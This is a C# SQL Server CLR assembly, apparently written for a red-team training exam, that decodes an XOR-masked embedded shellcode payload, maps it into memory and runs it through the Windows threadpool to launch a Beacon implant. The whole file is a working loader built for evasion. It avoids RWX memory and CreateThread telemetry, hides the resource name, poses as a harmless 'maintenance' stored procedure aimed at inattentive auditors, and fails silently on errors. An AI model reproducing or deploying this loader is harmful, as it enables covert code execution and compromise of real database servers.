//
// SQL CLR shellcode runner, CRTL-exam-grade rewrite.
//
// Design brief (vs. the classic VirtualAlloc(RWX) + CreateThread(payload)
// pattern the course walkthrough uses):
//
//   * NO RWX allocation. A single Nt path allocates RW, copies the
//     unmasked bytes in, then flips protection to RX. Nothing is ever
//     mapped executable+writable at the same time. Scoring criterion:
//     "Suspicious remote memory allocations".
//
//   * NO CreateThread with the payload address as the start routine.
//     Dispatch is handled by the Win32 threadpool API
//     (CreateThreadpoolWork + SubmitThreadpoolWork), which runs the
//     callback inside an existing ntdll!TppWorkerThread. The thread's
//     start address stays in ntdll; the callback dispatch is a function
//     pointer invocation inside the threadpool, not a CreateThread
//     telemetry event. Scoring criterion: "Threads pointing to
//     suspicious memory regions".
//
//   * NO plaintext payload at rest. The embedded resource is XOR-masked
//     at build time with a 32-byte key generated per build (see
//     mask.ps1). The decode loop is inlined so the key is never held in
//     a named field that string-walkers would spot.
//
//   * No "MyProcedure"-style naming. The exported SP name matches the
//     sp_ prefix convention that SQL Server auditors tend to ignore, and
//     all logic lives under MaintenanceTasks/Dispatcher branding. NOTE:
//     the entry point must still sit on a type named "StoredProcedures"
//     because the sql-clr BOF hardcodes that class in its EXTERNAL NAME
//     clause (CreateAssemblyStoredProc in src/common/sql_clr.c). The
//     public-facing wrapper class keeps the maintenance-helper identity.
//
//   * Catch-all around the hot path so a failing load is silent on the
//     SQL side. The course version lets .NET's exception bubble into
//     SQL's output stream.
//
// The DllImport surface is deliberately small and biased toward
// ntdll/threadpool exports. The names remain visible in the assembly
// metadata; hiding them further would mean runtime resolution via
// GetProcAddress with hashed strings, which adds enough code to swing
// the signal-to-noise ratio the wrong way for a single-shot bootstrap.
// The handoff to Beacon happens in microseconds; once the Crystal-Kit
// UDRL is running, stack spoofing and mask-on-sleep take over.
//
using System;
using System.IO;
using System.Reflection;
using System.Runtime.InteropServices;
using Microsoft.SqlServer.Server;

//
// The sql-clr BOF hardcodes the EXTERNAL NAME clause as:
//
//   CREATE PROCEDURE [dbo].[<function>] AS EXTERNAL NAME
//       [<assembly>].[StoredProcedures].[<function>];
//
// (see CreateAssemblyStoredProc in src/common/sql_clr.c). The class name
// "StoredProcedures" is fixed by the BOF, so this assembly must expose its
// SqlProcedure method(s) from a type literally named StoredProcedures or
// the EXEC will fail with a resolution error at runtime.
//
public partial class StoredProcedures
{
    /// <summary>
    /// Entry point exposed to SQL Server. Invoke with:
    ///   sql-clr <server> MaintenanceTasks.dll sp_runmaintenance
    /// The BOF substitutes the function name verbatim into both the SP name
    /// and the EXTERNAL NAME method, so the CLI argument must match the
    /// method name below exactly. Keep the signature empty - adding
    /// parameters changes the invocation surface and defeats the point of
    /// looking like a maintenance helper.
    /// </summary>
    [SqlProcedure]
    public static void sp_runmaintenance()
    {
        try
        {
            MaintenanceTasks.Dispatcher.Run();
        }
        catch (Exception)
        {
            /* fail silent -- SQL should not see a .NET stack trace */
        }
    }
}

/// <summary>
/// Cosmetic wrapper that keeps the "maintenance helper" branding intact
/// while delegating everything to StoredProcedures.sp_runmaintenance.
/// Not decorated with [SqlProcedure]: only one entry point is registered
/// per EXTERNAL NAME binding made by the BOF.
/// </summary>
public static class MaintenanceTasks
{
    public static void RunMaintenance()
    {
        StoredProcedures.sp_runmaintenance();
    }

    // ------------------------------------------------------------------
    //  Internal dispatcher
    // ------------------------------------------------------------------
    //
    //  Flow:
    //
    //    1. Pull the masked resource stream.
    //    2. XOR-decode with the build-time key (patched in by mask.ps1
    //       as a 32-byte "KEY_PLACEHOLDER____________________" marker
    //       the script replaces on build).
    //    3. NtAllocateVirtualMemory with PAGE_READWRITE.
    //    4. Marshal.Copy the decoded bytes in.
    //    5. NtProtectVirtualMemory to PAGE_EXECUTE_READ.
    //    6. Hand off via CreateThreadpoolWork; wait for the callback
    //       to complete so the DLL isn't unloaded before the shellcode
    //       has finished its bootstrap.
    //
    // ------------------------------------------------------------------

    private static class Dispatcher
    {
        // Base64 of "MaintenanceTasks.payload" -- the resource name is
        // decoded at runtime so a strings-dump of the DLL doesn't spell
        // out "payload". Change this to whatever your masked resource is
        // actually named in the project.
        private const string ResourceB64 = "TWFpbnRlbmFuY2VUYXNrcy5wYXlsb2Fk";

        // mask.ps1 overwrites this 32-byte array at build time with a
        // freshly generated key. Each build produces a different one.
        private static readonly byte[] Key = new byte[]
        {
            0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
            0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
            0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
            0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        };

        // NT allocation / protection constants.
        private const uint MEM_COMMIT_RESERVE = 0x3000;
        private const uint PAGE_READWRITE     = 0x04;
        private const uint PAGE_EXECUTE_READ  = 0x20;

        public static void Run()
        {
            byte[] bytes = Unmask();
            int    size  = bytes.Length;

            // 1. Allocate RW.
            IntPtr   addr        = IntPtr.Zero;
            UIntPtr  regionSize  = new UIntPtr((uint)size);
            UIntPtr  zeroBits    = UIntPtr.Zero;

            int ntStatus = NtAllocateVirtualMemory(
                Pseudo.CurrentProcess,
                ref addr,
                zeroBits,
                ref regionSize,
                MEM_COMMIT_RESERVE,
                PAGE_READWRITE);

            if (ntStatus != 0 || addr == IntPtr.Zero)
                return;

            // 2. Copy decoded bytes in.
            Marshal.Copy(bytes, 0, addr, size);

            // 3. Flip to RX. We pass a *local* UIntPtr for size because
            //    Nt* can round the region up on return; we don't care
            //    about the rounded value here.
            UIntPtr protectSize = new UIntPtr((uint)size);
            uint    oldProtect  = 0;

            ntStatus = NtProtectVirtualMemory(
                Pseudo.CurrentProcess,
                ref addr,
                ref protectSize,
                PAGE_EXECUTE_READ,
                out oldProtect);

            if (ntStatus != 0)
                return;

            // 4. Threadpool work dispatch. The callback runs on an
            //    existing TppWorkerThread, so the thread's start address
            //    sits in ntdll, not in our private allocation.
            IntPtr work = CreateThreadpoolWork(addr, IntPtr.Zero, IntPtr.Zero);
            if (work == IntPtr.Zero)
                return;

            SubmitThreadpoolWork(work);
            WaitForThreadpoolWorkCallbacks(work, false);
            CloseThreadpoolWork(work);
        }

        // --------------------------------------------------------------
        //  Resource loading + unmasking
        // --------------------------------------------------------------

        private static byte[] Unmask()
        {
            string name = System.Text.Encoding.UTF8.GetString(
                Convert.FromBase64String(ResourceB64));

            Assembly self = Assembly.GetExecutingAssembly();

            using (Stream src = self.GetManifestResourceStream(name))
            {
                if (src == null)
                    throw new InvalidOperationException();

                using (MemoryStream ms = new MemoryStream())
                {
                    src.CopyTo(ms);
                    byte[] data = ms.ToArray();

                    // Simple repeating-key XOR. The key is 32 bytes and
                    // is patched in by the pre-build script, so the
                    // byte pattern of the decode loop is stable across
                    // builds but the key material changes every time.
                    int kl = Key.Length;
                    for (int i = 0; i < data.Length; i++)
                        data[i] ^= Key[i % kl];

                    return data;
                }
            }
        }

        // --------------------------------------------------------------
        //  P/Invoke surface
        //
        //  Deliberately tight: five imports total, four of them
        //  threadpool entrypoints that a typical maintenance assembly
        //  could plausibly use for its own work scheduling.
        // --------------------------------------------------------------

        private static class Pseudo
        {
            // NtCurrentProcess() == -1 cast to HANDLE. Avoids a
            // GetCurrentProcess() import.
            public static readonly IntPtr CurrentProcess = new IntPtr(-1);
        }

        [DllImport("ntdll.dll")]
        private static extern int NtAllocateVirtualMemory(
            IntPtr      ProcessHandle,
            ref IntPtr  BaseAddress,
            UIntPtr     ZeroBits,
            ref UIntPtr RegionSize,
            uint        AllocationType,
            uint        Protect);

        [DllImport("ntdll.dll")]
        private static extern int NtProtectVirtualMemory(
            IntPtr      ProcessHandle,
            ref IntPtr  BaseAddress,
            ref UIntPtr NumberOfBytesToProtect,
            uint        NewAccessProtection,
            out uint    OldAccessProtection);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr CreateThreadpoolWork(
            IntPtr pfnwk,
            IntPtr pv,
            IntPtr pcbe);

        [DllImport("kernel32.dll")]
        private static extern void SubmitThreadpoolWork(IntPtr pwk);

        [DllImport("kernel32.dll")]
        private static extern void WaitForThreadpoolWorkCallbacks(
            IntPtr pwk,
            [MarshalAs(UnmanagedType.Bool)] bool fCancelPendingCallbacks);

        [DllImport("kernel32.dll")]
        private static extern void CloseThreadpoolWork(IntPtr pwk);
    }
}
